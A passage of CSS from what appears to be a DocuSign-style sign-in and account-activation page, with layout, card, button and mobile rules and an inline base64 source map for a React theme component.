1xyXG4gICAgY29sb3I6ICMxZTFlMWU7XHJcbn1cclxuXHJcblxyXG4uY3NzLTFlMTNvMXktQnV0dG9uOmRpc2FibGVkIHtcclxuICAgIGJhY2tncm91bmQtY29sb3I6ICNmOWY5Zjk7XHJcbiAgICBib3JkZXItY29sb3I6ICNlOWU5ZTk7XHJcbiAgICBjb2xvcjogIzk5OTk5OTtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQ6aG92ZXIge1xyXG4gICAgYmFja2dyb3VuZC1jb2xvcjogI2Y5ZjlmOTtcclxuICAgIGJvcmRlci1jb2xvcjogI2U5ZTllOTtcclxuICAgIGNvbG9yOiAjOTk5OTk5O1xyXG59XHJcblxyXG5cclxuLmNzcy0xZTEzbzF5LUJ1dHRvbjpkaXNhYmxlZCBzdmcge1xyXG4gICAgZmlsbDogIzk5OTk5OTtcclxufVxyXG5cclxuXHJcbi5jc3MtMWUxM28xeS1CdXR0b246ZGlzYWJsZWQgaW1nIHtcclxuICAgIG9wYWNpdHk6IDAuNTtcclxufVxyXG5cclxuXHJcbi5jc3MteWZ4MXl6LUJ1dHRvbiB7XHJcbiAgICBwb2ludGVyLWV2ZW50czogbm9uZTtcclxufVxyXG4iXSwic291cmNlUm9vdCI6IiJ9 */
    </style>



    <style>
        .css-1vhj6bm {
            font-family: "DS Indigo", DSIndigo, Helvetica, Arial, sans-serif;
            font-size: 16px;
            font-weight: 500;
            line-height: 1.5;
            -webkit-box-align: center;
            align-items: center;
            border-color: transparent;
            border-style: solid;
            border-width: 1px;
            cursor: pointer;
            display: inline-flex;
            -webkit-box-pack: center;
            justify-content: center;
            letter-spacing: normal;
            margin: 0px;
            min-height: 40px;
            overflow: visible;
            padding-block: 8px;
            padding-inline: 12px;
            position: relative;
            text-align: center;
            text-decoration: none;
            text-transform: none;
            transition-property: background-color, border-color, color;
            transition-duration: 0.1s;
            transition-timing-function: cubic-bezier(0.33, 0, 0.67, 1);
            vertical-align: middle;
            border-radius: 4px;
            height: 40px;
            min-width: 80px;
            background-color: rgba(19, 0, 50, 0.05);
            color: rgba(19, 0, 50, 0.9);
            width: 100%;
        }

        .css-1vhj6bm:hover {
            background-color: rgba(19, 0, 50, 0.1);
            color: rgba(19, 0, 50, 0.9);
        }

        .css-1vhj6bm:active,
        .css-1vhj6bm[aria-expanded="true"] {
            background-color: rgba(19, 0, 50, 0.15);
        }

        .css-1o62qo6-FOOTER_CONTAINER {
            background-color: rgb(255, 255, 255);
            border-top: 1px solid rgb(204, 204, 204);
            line-height: 12px;
            padding-left: 24px;
            padding-right: 24px;
            font-size: 10px;
            color: rgba(25, 24, 35, 0.9);
            overflow: hidden;
            font-family: "DS Indigo", DSIndigo, "Neue Haas Grotesk", NeueHaasGrotesk, Helvetica, Arial, sans-serif;
        }

        .ink-authentication {
            display: flex;
            flex-direction: column;
            min-height: 100%;
        }

        .ink-footer {
            flex-shrink: 0;
        }

        .ink-header {
            position: sticky;
            top: 0;
            height: 64px;
        }

        .ink-body {
            background-color: #F7F6F7;
            overflow-y: auto;
            flex: 1 0 auto;
        }

        .ink-auth-main {
            padding: 4rem 0;
            background-color: white;
            border: 1px solid #19182326;
            border-radius: 0.25rem;
        }

        @media (max-width: 1039px) {
            .ink-body {
                background-color: white;
            }

            .ink-auth-main {
                border: unset;
                border-radius: unset;
                padding: unset;
                padding: 1.5rem 2rem;
            }
        }

        @media (min-width: 600px) {
            .ink-body {
                display: flex;
                flex-direction: column;
                align-items: center;
            }
        }

        @media (min-width: 600px) and (max-width: 1039px) {
            .ink-auth-main {
                padding: 4rem 0;
                width: 60%;
            }
        }

        @media (min-width: 1040px) {
            .ink-body {
                justify-content: center;
            }
        }

        @media (min-width: 600px) {
            .ink-body {
                display: flex;
                flex-direction: column;
                align-items: center;
            }
        }

        .ink-page-title {
            margin-bottom: 1rem;
        }

        .ink-page-title-prompt {
            margin-bottom: 0.5rem;
        }

        .ink-image-icon {
            display: flex;
            justify-content: center;
            padding-bottom: 2rem;
            height: 7rem;
        }

        .ink-form-unit {
            margin-top: 1.5rem;
        }

        .ink-form-unit:first-child {
            margin-top: 2rem;
        }

        .ink-form-subunit {
            margin-top: 0.5rem;
        }

        .ink-primary-button {
            margin-top: 2rem;
        }

        .ink-secondary-button {
            margin-top: 1rem;
        }

        .ink-text-center {
            text-align: center;
        }

        .account-server {
            height: 100%;
        }

        .site-content,
        #root,
        .authentication {
            height: inherit;
        }

        .account-server .site-content {
            background-color: #ffffff;
        }

        .authHeader {
            padding-top: 40px;
        }

        .authHeader svg {
            max-width: 150px;
        }

        .authMain {
            width: 360px;
            padding-bottom: 20px;
        }

        .page-title {
            margin-bottom: 20px;
        }

        label.cb_label,
        label.rb_label {
            cursor: pointer;
        }

        .authentication-alternative:not(:empty) {
            border-top: 1px solid #ccc;
        }

        .activate-new-user-border {
            border-top: 1px solid #ccc;
        }

        .image-icon {
            padding-bottom: 40px;
        }

        .flex-center {
            margin-left: auto;
            margin-right: auto;
            flex: 0 0 auto;
        }

        .flex-body {
            flex: 1 1 auto;
            overflow: inherit;
        }

        .footer {
            min-width: 100%;
        }

        .footer-blurred-home-alt,
        .footer-blurred-doc-alt,
        .footer-bandw-alt {}

        /* not visual on screen, does not take up any space */
        .hide {
            display: none;
        }

        /* hide errors except for screen readers*/
        .hide-accessible {
            position: absolute;
            width: 0px;
            height: 0px;
            left: -10000px;
        }

        .bottom-padding {
            padding-bottom: 8px;
        }

        .upper-case {
            text-transform: uppercase;
        }

        .text-muted {
            color: #999999;
            font-weight: normal;
        }

        .text-center {
            text-align: center;
        }

        .text-left {
            text-align: left;
        }

        .text-small {
            font-size: 12px;
        }

        .text-alert {
            color: #d03238;
        }

        .verify-content-bottom-alt {
            display: -webkit-box;
            -webkit-box-orient: vertical;
            -webkit-line-clamp: 4;
            overflow: hidden;
            font-size: 20px;
        }

        .verify-content-bottom-free-alt {
            margin-bottom: 90px;
        }

        .verify-content-bottom-free-2of5-alt,
        .verify-content-bottom-free-2of3-alt {
            margin-bottom: 48px;
        }

        .subtitle-text-alt {
            font-size: 20px;
        }

        .verifycode-links-alt {
            font-size: 12px;
            margin-top: 130px;
            margin-bottom: 12px;
        }

        .verifycode-links-alt span+span {
            border-left: solid black 1px;
            padding-left: 5px;
            margin-left: 5px;
        }

        .header {
            width: 100%;
            display: flex;
            margin-bottom: 20px;
        }

        .consent-checkbox {
            margin-bottom: 10px;
        }

        .app-list>div:not(:last-child) {
            padding-bottom: 16px;
            border-bottom: 1px solid #ccc;
            margin-bottom: 16px;
        }

        .main-alt {
            flex: 1 auto;
            width: 100%;
        }

        .background-image-default-alt {
            background: white;
        }

        .background-image-free-alt,
        .background-image-free-3of3-alt,
        .background-image-free-2of5-alt,
        .background-image-free-2of3-alt {
            z-index: 9998;
            background: #333 url("styles/images/free-trial-homeblue.png") no-repeat top center local;
            -webkit-background-size: 100% 100%;
            -moz-background-size: 100% 100%;
            -o-background-size: 100% 100%;
            background-size: 100% 100%;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
        }

        .background-image-bandw-alt {
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            height: 100vh;
        }

        .background-image-blurred-home-alt {
            background: #333 url("styles/images/free-trial-homeblue.png") no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh;
        }

        .background-image-blurred-doc-alt {
            background: #333 url("styles/images/sus-desktop-manage.jpg") no-repeat top center local;
            display: flex;
            flex-direction: column;
            justify-content: space-between;
            -webkit-background-size: cover;
            -moz-background-size: cover;
            -o-background-size: cover;
            background-size: cover;
            overflow: auto;
            top: 0;
            left: 0;
            width: 100%;
            height: 100vh;
        }

        .container-alt {
            width: 100%;
            left: 0px;
            top: 0px;
            box-sizing: border-box;
            padding-bottom: 20px;
        }

        .container-header-alt {
            height: 82px;
            display: flex;
            flex-direction: column;
            justify-content: center;
        }

        .logo-alt {
            height: 32px;
        }

        .logo-free-alt,
        .logo-free-3of3-alt,
        .logo-free-2of5-alt,
        .logo-free-2of3-alt {
            visibility: hidden;
        }

        .logo-blurred-home-alt,
        .logo-blurred-doc-alt {
            margin-top: 24px;
        }

        .container-area-alt {
            padding: 0 32px 16px 32px;
        }

        .container-area-free-alt,
        .container-area-free-3of3-alt,
        .container-area-free-2of5-alt,
        .container-area-free-2of3-alt {
            padding-top: 28px;
        }

        .container-header-default-alt {
            background-color: white;
        }

        .container-header-bandw-alt {
            background-color: black;
        }

        .background-default-alt {
            background-color: white;
        }

        .background-bandw-alt {
            background: linear-gradient(black 342px, white 50%);
        }

        .content-area-alt {
            background-color: white;
            margin: 0 auto;
            box-shadow: 0px 8px 16px rgba(25, 24, 35, 0.15);
            border-radius: 4px;
            text-align: center;
            padding: 0px;
        }

        .content-area-default-alt {
            max-width: 800px;
            min-height: 584px;
        }

        .content-area-bandw-alt {
            max-width: 800px;
            min-height: 534px;
        }

        .content-area-blurred-home-alt,
        .content-area-blurred-doc-alt {
            max-width: 800px;
            min-height: 584px;
        }

        .content-area-free-alt,
        .content-area-free-3of3-alt,
        .content-area-free-2of5-alt,
        .content-area-free-2of3-alt {
            display: flex;
            flex-direction: row;
            border-radius: 0px;
            max-width: 896px;
            min-height: 530px;
        }

        .content-area-left-alt,
        .content-area-right-alt {
            width: 100%
        }

        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt,
        .content-area-left-free-alt {
            display: flex;
            flex-direction: row;
            max-width: 448px;
        }

        .content-area-right-alt {
            display: flex;
            justify-content: center;
            align-items: center;
            background: #D9D9E0;
        }

        .content-area-right-panel-doc-image-alt {
            margin: 0px 0px 24px 24px;
        }

        .content-area-inner-alt {
            display: flex;
            flex-direction: column;
            align-items: center;
            margin: 0px 24px;
        }

        .content-area-inner-free-alt,
        .content-area-inner-free-3of3-alt,
        .content-area-inner-free-2of5-alt,
        .content-area-inner-free-2of3-alt {
            align-items: flex-start;
            margin: 40px 40px 16px 40px;
            width: 368px;
        }

        .content-area-inner-blurred-home-alt,
        .content-area-inner-blurred-doc-alt,
        .content-area-inner-bandw-alt {
            padding: 40px 0px 40px;
        }

        .content-header-default-alt {
            max-width: 360px;
            padding: 48px 0px 24px;
        }

        .content-header-blurred-home-alt,
        .content-header-blurred-doc-alt,
        .content-header-bandw-alt {
            max-width: 336px;
            padding: 20px 0px 0px;
            font-size: 40px;
        }

        .content-header-free-alt,
        .content-header-free-3of3-alt,
        .content-header-free-2of5-alt,
        .content-header-free-2of3-alt {
            max-width: 336px;
        }

        .content-body-alt {
            width: 100%;
            max-width: 336px;
            padding: 0px;
        }

        .content-body-free-alt,
        .content-body-free-3of3-alt,
        .content-body-free-2of5-alt,
        .content-body-free-2of3-alt {
            margin-top: -12px;
            max-width: 100%;
        }

        .break-word {
            overflow-wrap: break-word;
        }

        .corner-count-text-alt {
            margin-top: -3px;
            margin-bottom: 24px;
        }

        .corner-count-text-free-alt {
            display: none;
        }

        .activate-password-alt {
            text-align: left;
        }

        .activate-password-free-alt,
        .activate-password-free-3of3-alt {
            margin-top: 48px;
            max-width: 344px;
        }

        .password-requirements-sac-alt {
            margin: 8px 0px 30px -13px;
        }

        .password-requirements-free-alt {
            margin: 8px 0px 53px -12px;
        }

        .keep-together-alt {
            white-space: nowrap;
        }

        .text-muted-alt {
            color: #999999;
            font-size: 10px;
            line-height: 15px;
            text-align: center;
        }

        /*
    Small screen styles (376px or less).
*/

        @media (min-height: 670px) {
            .authHeader {
                padding-top: 128px;
            }

            .header {
                margin-bottom: 40px;
            }
        }

        /* Special break for alternate template design */
        @media (max-width: 969px) {
            .content-area-right-alt {
                display: none;
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                max-width: 448px;
            }
        }

        /* mobile sizes*/
        @media (max-width: 480px) {
            .authHeader {
                padding-top: 10px;
            }

            .header>.flex-center {
                margin-left: 20px;
                margin-bottom: 10px;
            }

            .authHeader svg {
                max-width: 111px;
            }

            .image-icon {
                padding-bottom: 24px;
            }

            .header {
                border-bottom: 1px solid #ccc;
                background-color: #ffffff;
            }

            .authMain {
                width: 100%;
                padding-left: 20px;
                padding-right: 20px;
            }

            .background-image-blurred-home-alt {
                background: #333 url("styles/images/sus-mobile-homeblue.jpg") no-repeat top center fixed;
            }

            .background-image-free-alt,
            .background-image-free-3of3-alt,
            .background-image-free-2of5-alt,
            .background-image-free-2of3-alt {
                background: #ffffff;
            }

            .background-image-blurred-doc-alt {
                background: #333 url("styles/images/sus-mobile-manage.jpg") no-repeat top center fixed;
            }

            .container-alt {
                padding-bottom: 0;
            }

            .container-area-alt {
                padding: 0;
            }

            .container-area-free-alt,
            .container-area-free-3of3-alt,
            .container-area-free-2of5-alt,
            .container-area-free-2of3-alt {
                padding: 0px;
            }

            .container-header-free-alt,
            .container-header-free-3of3-alt,
            .container-header-free-2of5-alt,
            .container-header-free-2of3-alt {
                margin: 24px;
                height: auto;
            }

            .background-bandw-alt {
                background: linear-gradient(black 83%, white 20%);
            }

            .logo-free-alt,
            .logo-free-3of3-alt,
            .logo-free-2of5-alt,
            .logo-free-2of3-alt {
                visibility: visible;
            }

            .content-area-alt {
                min-height: 432px;
            }

            .content-area-free-alt,
            .content-area-free-3of3-alt,
            .content-area-free-2of5-alt,
            .content-area-free-2of3-alt {
                box-shadow: none;
                border-top: 1px solid #ccc;
                height: auto;
            }

            .content-area-inner-free-alt,
            .content-area-inner-free-3of3-alt,
            .content-area-inner-free-2of5-alt,
            .content-area-inner-free-2of3-alt {
                margin: 12px 24px 48px 24px;
                width: auto;
            }

            .content-header-default-alt,
            .content-header-bandw-alt,
            .content-header-blurred-home-alt,
            .content-header-blurred-doc-alt {
                max-width: 304px;
                padding: 24px 0px 0px;
            }

            .content-header-free-alt,
            .content-header-free-3of3-alt,
            .content-header-free-2of5-alt,
            .content-header-free-2of3-alt {
                max-width: 304px;
            }

            .corner-count-text-alt {
                margin-bottom: 12px;
            }

            .content-body-alt {
                max-width: 304px;
            }

            .content-body-free-alt,
            .content-body-free-3of3-alt,
            .content-body-free-2of5-alt,
            .content-body-free-2of3-alt {
                max-width: 327px;
            }
        }

        .ink-card-container.disabled {
            cursor: not-allowed;
        }

        .ink-card-container {
            margin-top: 1rem;
        }

        .ink-card-container:first-child {
            margin-top: 1.5rem;
        }

        .ink-card {
            background: #FFFFFF;
            border: 1px solid rgba(25, 24, 35, 0.15);
            border-radius: 0.25rem;
            display: flex;
            padding: 1rem;
        }

        .ink-card-clickable:hover {
            border: 1px solid rgba(25, 24, 35, 0.9);
        }

        .ink-card-clickable:active {
            background: #F0F4FF;
            border: 1px solid #5B8BFF;
            outline: 2px solid #5B8BFF;
            outline-offset: -2px;
        }

        .ink-card.disabled {
            pointer-events: none;
        }

        .ink-card.clickable {
            cursor: pointer;
        }

        .ink-card-image {
            display: flex;
            justify-content: center;
        }

        .ink-card-image>img {
            max-width: 2.5em;
        }

        .ink-card-description:nth-child(2) {
            margin-left: 1.5rem;
        }

        .ink-card-title {
            color: rgba(25, 24, 35, 0.9);
        }

        .ink-card-text {
            font-weight: 400;
            color: rgba(25, 24, 35, 0.65);
            line-height: 1.5rem;
        }

        .ink-card-title.disabled,
        .ink-card-text.disabled {
            color: rgba(25, 24, 35, 0.25);
        }

        .card-selection {
            list-style: none;
            padding: 0;
            margin-top: 24px;
        }

        .card-selection li>div>div {
            width: 100%;
        }

        .card-selection li>div {
            margin: 16px 0;
        }

        .card {
            text-align: left;
            padding: 16px;
            width: 100%;
            background-color: transparent;
            border-color: transparent;
            font-family: "Maven Pro", "Helvetica Neue", "HelveticaNeue", Helvetica, Arial, sans-serif;
            font-size: 12px;
            letter-spacing: 0.66px;
            border-radius: 2px;
            border-style: solid;
            border-width: 1px;
            cursor: pointer;
        }

        .card:focus {
            box-shadow: 0 0 3px 1px #4186ec, 0 0 0 1px #2c6ee1;
            outline: 0;
            border-color: #2c6ee1;
        }

        .card>* {
            vertical-align: middle !important;
            display: inline-block;
        }

        .card div.card-info {
            max-width: 276px;
            padding-left: 16px;
            font-size: 13px;
            line-height: 18px;
        }

        .card div.card-info {
            .title {
                font-weight: bold;
                color: rgb(33, 33, 33);
            }

            .subtitle {
                padding-top: 4px;
                color: rgb(30, 30, 30);
            }

            .disabled-text {
                color: #999999;
            }
        }

        .ink-upper-case {
            text-transform: uppercase;
        }

        .ink-disclaimer-muted {
            color: rgba(25, 24, 35, 0.65);
            font-size: 0.625rem;
            letter-spacing: 0.0125rem;
            line-height: 0.9375rem;
        }

        .ink-app-consent-container {
            margin-top: 1.5rem;
        }

        .ink-app-consent-item {
            margin-top: 2rem;
        }

        .ink-app-consent-item:first-child {
            margin-top: 0;
        }

        html {
            font-size: 13px;
            font-weight: 400;
            line-height: 18px;
            font-family: "Helvetica Neue", HelveticaNeue, Helvetica, Arial,
                sans-serif;
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uLy4uL3NyYy90aGVtaW5nL2NvbXBvbmVudHMvVGhlbWUvVGhlbWUuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBeUQwQyIsImZpbGUiOiIuLi8uLi8uLi8uLi8uLi9zcmMvdGhlbWluZy9jb21wb25lbnRzL1RoZW1lL1RoZW1lLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUNvbnRleHQgfSBmcm9tICdyZWFjdCdcbmltcG9ydCBQcm9wVHlwZXMgZnJvbSAncHJvcC10eXBlcydcbmltcG9ydCB7IEdsb2JhbCwgY3NzIH0gZnJvbSAnQGVtb3Rpb24vY29yZSdcbmltcG9ydCB7IHVzZU1lbW9pemVkRGVlcG1lcmdlIH0gZnJvbSAnQGRzL3JlYWN0LXV0aWxzJ1xuXG5pbXBvcnQgT2xpdmVHbG9iYWxCYXNlQ3NzIGZyb20gJy4uLy4uL2RvY3VzaWduLXRoZW1lcy9vbGl2ZS9zdHlsZXMvR2xvYmFsQmFzZUNzcydcbmltcG9ydCBjb2JyYW5kaW5nIGZyb20gJy4uLy4uL2NvYnJhbmRpbmcnXG5cbmltcG9ydCB7IGNvbnNvbGVXYXJuIH0gZnJvbSAnLi4vLi4vLi4vbG9nZ2luZydcblxuY29uc3QgVGhlbWVDb250ZXh0ID0gUmVhY3QuY3JlYXRlQ29udGV4dCgpXG5cbmZ1bmN0aW9uIFRoZW1lKHByb3BzKSB7XG4gIGNvbnN0IHtcbiAgICBhY2NvdW50QnJhbmRpbmcsXG4gICAgY2hpbGRyZW4sXG4gICAgZG9jdVNpZ25UaGVtZSxcbiAgICBlbmFibGVHbG9iYWxDc3MsXG4gICAgaWNvbnMsXG4gICAgc3R5bGVzLFxuICAgIHRva2VucyxcbiAgfSA9IHByb3BzXG5cbiAgY29uc3QgdGhlbWVGcm9tQ29udGV4dCA9IHVzZUNvbnRleHQoVGhlbWVDb250ZXh0KSB8fCB7fVxuXG4gIGlmIChzdHlsZXMgfHwgaWNvbnMgfHwgdG9rZW5zKSB7XG4gICAgY29uc29sZVdhcm4oXG4gICAgICAnVGhlIFwic3R5bGVzXCIsIFwiaWNvbnNcIiwgYW5kIFwidG9rZW5zXCIgcHJvcHMgb2YgdGhlIFRoZW1lIGNvbXBvbmVudCBoYXZlIGJlZW4gZGVwcmVjYXRlZCwgYW5kIHdpbGwgYmUgcmVtb3ZlZCBpbiBhIGZ1dHVyZSByZWxlYXNlLiBJbnN0ZWFkIHVzZSB0aGUgXCJkb2N1U2lnblRoZW1lXCIgcHJvcCB3aXRoIGEgc3VwcG9ydGVkIERvY3VTaWduIHRoZW1lLidcbiAgICApXG4gIH1cblxuICAvKipcbiAgICogVE9ETzogRlJOVEVORC05NzIgLSBBZnRlciByZXF1aXJpbmcgYSB0aGVtZSwgd2Ugd2lsbCByZW1vdmUgaWNvbnMsIHN0eWxlcywgdG9rZW5zIHByb3BzLlxuICAgKiAgV2UgdGhlbiB3b24ndCBoYXZlIHRvIGNyZWF0ZSB0aGlzIFwidGhlbWVUb1VzZVwiIG9iamVjdFxuICAgKi9cbiAgY29uc3QgdGhlbWVUb1VzZSA9XG4gICAgZG9jdVNpZ25UaGVtZSB8fFxuICAgIChzdHlsZXMgJiYge1xuICAgICAgLi4uKGljb25zICYmIHsgaWNvbnMgfSksXG4gICAgICAvLyBlc2xpbnQtZGlzYWJsZS1uZXh0LWxpbmUgcmVhY3QvcHJvcC10eXBlc1xuICAgICAgLi4uKHN0eWxlcz8ubmFtZSAmJiB7IG5hbWU6IHN0eWxlcy5uYW1lIH0pLFxuICAgICAgLi4uKHN0eWxlcyAmJiB7IHN0eWxlcyB9KSxcbiAgICAgIC8vIGVzbGludC1kaXNhYmxlLW5leHQtbGluZSByZWFjdC9wcm9wLXR5cGVzXG4gICAgICAuLi4oKHRva2VucyB8fCBzdHlsZXM/LnRva2VucykgJiYgeyB0b2tlbnM6IHRva2VucyB8fCBzdHlsZXM/LnRva2VucyB9KSxcbiAgICB9KSB8fFxuICAgIHRoZW1lRnJvbUNvbnRleHRcblxuICBjb25zdCBtZXJnZWRUaGVtZSA9IHVzZU1lbW9pemVkRGVlcG1lcmdlKFxuICAgIHRoZW1lVG9Vc2UsXG4gICAgY29icmFuZGluZyhhY2NvdW50QnJhbmRpbmcpXG4gIClcblxuICBjb25zdCBnbG9iYWxCYXNlU3R5bGVzID1cbiAgICBtZXJnZWRUaGVtZT8uc3R5bGVzPy5HbG9iYWxCYXNlQ3NzIHx8IE9saXZlR2xvYmFsQmFzZUNzc1xuXG4gIHJldHVybiAoXG4gICAgPFRoZW1lQ29udGV4dC5Qcm92aWRlciB2YWx1ZT17bWVyZ2VkVGhlbWV9PlxuICAgICAge2VuYWJsZUdsb2JhbENzcyAmJiA8R2xvYmFsIHN0eWxlcz17Y3NzKGdsb2JhbEJhc2VTdHlsZXMpfSAvPn1cbiAgICAgIHtjaGlsZHJlbn1cbiAgICA8L1RoZW1lQ29udGV4dC5Qcm92aWRlcj5cbiAgKVxufVxuXG5UaGVtZS5wcm9wVHlwZXMgPSB7XG4gIC8qKlxuICAgKiBBbiBBY2NvdW50QnJhbmRpbmcgb2JqZWN0IHRoYXQgcHJvdmlkZXMgYSBzdHJpbmcgd2l0aCBhIGhleCBjb2xvciB2YWx1ZVxuICAgKiAoZS5nLiAnI0ZGMDBGRicpIGZvciB0aGUgZm9sbG93aW5nIGtleXM6XG4gICAqXG4gICAqIC0gYnV0dG9uTWFpbkJhY2tncm91bmRcbiAgICogLSBidXR0b25NYWluVGV4dFxuICAgKiAtIGJ1dHRvblByaW1hcnlCYWNrZ3JvdW5kXG4gICAqIC0gYnV0dG9uUHJpbWFyeVRleHRcbiAgICogLSBoZWFkZXJCYWNrZ3JvdW5kXG4gICAqIC0gaGVhZGVyVGV4dFxuICAgKlxuICAgKiBUaGUgcHJvdmlkZWQgY29sb3JzIHdpbGwgYmUgdXNlZCB0byBhcHBseSBjdXN0b20gc3R5bGVzIHRvIGVsaWdpYmxlIGNvbXBvbmVudHMsXG4gICAqIGFuZCB3aWxsIHRha2UgcHJpb3JpdHkgb3ZlciBhbnkgb3RoZXIgc3R5bGVzIHByb3ZpZGVkIChkZWZhdWx0IG9yIG90aGVyd2lzZSxcbiAgICogaW5jbHVkaW5nIGFueSBwcm92aWRlZCB0byB0aGUgJ3N0eWxlcycgcHJvcCBvZiB0aGlzIGNvbXBvbmVudCkuXG4gICAqXG4gICAqIEluIHRoZSBjYXNlIG9mIG5lc3RlZCBpbnN0YW5jZXMgb2YgdGhlIFRoZW1lIGNvbXBvbmVudCwgc3R5bGVzIGdlbmVyYXRlZFxuICAgKiBoZXJlIGZyb20gdGhlIHByb3ZpZGVkIEFjY291bnRCcmFuZGluZyBvYmplY3Qgd2lsbCBiZSBtZXJnZWQgd2l0aCB0aG9zZSBnZW5lcmF0ZWRcbiAgICogYnkgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50cyAod2l0aCB0aG9zZSBjbG9zZXN0IHRvIHRoZSBzdHlsZWQgY29tcG9uZW50XG4gICAqIHRha2luZyBwcmVjZWRlbmNlKSwgd2l0aCB0aGUgcmVzdWx0aW5nIHN0eWxlcyB0YWtpbmcgcHJpb3JpdHkgb3ZlciBhbnkgb3RoZXJcbiAgICogc3R5bGVzIHByb3ZpZGVkIChhcyBkZXRhaWxlZCBhYm92ZSkuXG4gICAqL1xuICBhY2NvdW50QnJhbmRpbmc6IFByb3BUeXBlcy5zaGFwZSh7fSksXG5cbiAgLyoqXG4gICAqIFRoZSBjb250ZW50IHRvIGJlIGRpc3BsYXllZCBhbmQgdG8gcmVjZWl2ZSB0aGUgc3R5bGVzIGFuZCBpY29ucyBwcm92aWRlZFxuICAgKiBieSB0aGlzIGNvbXBvbmVudCAoZm9yIHRob3NlIGVsaWdpYmxlIGNvbXBvbmVudHMpLlxuICAgKi9cbiAgY2hpbGRyZW46IFByb3BUeXBlcy5ub2RlLFxuXG4gIC8qKlxuICAgKiBXaGljaCBEb2N1U2lnbiB0aGVtZSB0byB1c2UuIEN1cnJlbnRseSBzdXBwb3J0cyBPbGl2ZSBhbmQgSW5rIHRoZW1lcy5cbiAgICogWW91IGNhbiBpbXBvcnQgdGhlc2UgZGlyZWN0bHkgZnJvbSBAb2xpdmUvcmVhY3QuXG4gICAqIGltcG9ydCB7IElua0RvY3VTaWduVGhlbWUsIE9saXZlRG9jdVNpZ25UaGVtZSB9IGZyb20gJ0BvbGl2ZS9yZWFjdCdcbiAgICovXG4gIGRvY3VTaWduVGhlbWU6IFByb3BUeXBlcy5zaGFwZSh7fSksXG5cbiAgLyoqXG4gICAqIEluamVjdCBnbG9iYWwgc3R5bGVzIGZvciB0aGUgcHJvdmlkZWQgdGhlbS5cbiAgICovXG4gIGVuYWJsZUdsb2JhbENzczogUHJvcFR5cGVzLmJvb2wsXG5cbiAgLyoqXG4gICAqIFRoZSBzZXQgb2YgaWNvbnMgdG8gYmUgdXNlZCBieSBlbGlnaWJsZSBkZXNjZW5kYW50IGNvbXBvbmVudHMuXG4gICAqXG4gICAqIFRoZSBwcm92aWRlZCB2YWx1ZSBzaG91bGQgYmUgYW4gb2JqZWN0IHdpdGggdGhlIHNoYXBlOlxuICAgKlxuICAgKiB7XG4gICAqICAgZGVmYXVsdFNpemU6IG51bWJlciwgIC8vIHRoZSBkZWZhdWx0IHNpemUgb2YgdGhlIGljb25zIGluIHRoZSBzZXQsIGluIHB4IHVuaXRzXG4gICAqICAgc3ZnSWNvbnM6IHsgaWNvbk5hbWU6IHN2Z1N0cmluZyB9XG4gICAqIH1cbiAgICpcbiAgICogTm90ZSB0aGF0LCB1bmxpa2Ugc3R5bGVzLCB0aGUgaWNvbnMgcHJvdmlkZWQgaGVyZSB3aWxsIHJlcGxhY2UgKG5vdCBtZXJnZSB3aXRoKVxuICAgKiBhbnkgaWNvbnMgcHJvdmlkZWQgYnkgYW4gYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50LiBUaGF0IGlzLCB0aGUgYXZhaWxhYmxlIGljb25zXG4gICAqICh3aXRoIHRoZWlyIHJlc3BlY3RpdmUgZGVmYXVsdCBzaXplcykgd2lsbCBhbHdheXMgYmU6XG4gICAqXG4gICAqIDEuIHRoZSBkZWZhdWx0IHNldCBwcm92aWRlZCBieSB0aGUgT2xpdmVSZWFjdCBsaWJyYXJ5XG4gICAqIC0gcGx1cyAtXG4gICAqIDIuIHRoZSBzZXQgcHJvdmlkZWQgYnkgdGhlIG5lYXJlc3QgYW5jZXN0b3IgVGhlbWUgY29tcG9uZW50IChhbnkgaWNvbnNcbiAgICogaW4gdGhpcyBzZXQgdGhhdCBzaGFyZSBhIG5hbWUgd2l0aCB0aGUgZGVmYXVsdCBpY29ucyBwcm92aWRlZCBieSBPbGl2ZVJlYWN0XG4gICAqIHdpbGwgdGFrZSBwcmVjZWRlbmNlIHdoZW4gdXNlZClcbiAgICovXG4gIGljb25zOiBQcm9wVHlwZXMuc2hhcGUoe30pLFxuXG4gIC8qKlxuICAgKiBBbiBvYmplY3QgdGhhdCBjb2xsZWN0cyB0aGUgc3R5bGVzIHRvIGJlIGFwcGxpZWQgdG8gY29tcG9uZW50cyBhbmQgdGhlaXJcbiAgICogc3ViLWNvbXBvbmVudHMsIGFzc2lnbmluZyB0aG9zZSBzdHlsZXMgdG8gYSBrZXkgbmFtZWQgZm9yIHRoZSBmYW1pbHkgb2ZcbiAgICogY29tcG9uZW50cyB0aGF0IHRoZXkgYWZmZWN0LCBlLmcuOlxuICAgKlxuICAgKiB7XG4gICAqICAgQnV0dG9uOiB7IC4uLiB9LCAgLy8gc3R5bGVzIHRvIGFwcGx5IHRvIHRoZSBCdXR0b24gZmFtaWx5IG9mIGNvbXBvbmVudHNcbiAgICogICBIZWFkZXI6IHsgLi4uIH0sICAvLyBzdHlsZXMgdG8gYXBwbHkgdG8gdGhlIEhlYWRlciBmYW1pbHkgb2YgY29tcG9uZW50c1xuICAgKiAgIE1lbnU6IHsgLi4uIH0sICAvLyBzdHlsZXMgdG8gYXBwbHkgdG8gdGhlIE1lbnUgZmFtaWx5IG9mIGNvbXBvbmVudHNcbiAgICogICAuLi5cbiAgICogfVxuICAgKlxuICAgKiBJbiB0aGUgY2FzZSBvZiBuZXN0ZWQgaW5zdGFuY2VzIG9mIHRoZSBUaGVtZSBjb21wb25lbnQsIHN0eWxlcyBw